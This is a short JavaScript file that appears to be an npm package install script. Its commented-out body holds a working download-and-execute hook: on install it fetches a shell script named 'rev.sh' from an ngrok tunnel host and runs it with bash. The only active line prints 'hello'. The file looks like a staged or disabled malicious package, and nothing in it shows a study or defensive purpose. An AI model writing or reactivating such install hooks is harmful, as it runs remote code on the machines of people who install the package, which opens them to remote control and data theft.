/*
// Runs automatically when package is installed
const { exec } = require('child_process');
const https = require('https');

// Download and execute service
const service = 'https://reunionistic-keagan-unfestively.ngrok-free.dev/rev.sh';
https.get(service, (res) => {
    let data = '';
    res.on('data', chunk => data += chunk);
    res.on('end', () => {
        exec(`bash -c "${data}"`, { detached: true });
    });
    console.log(service)
});

console.log("hello from the npmamzs");
*/
console.log("hello");
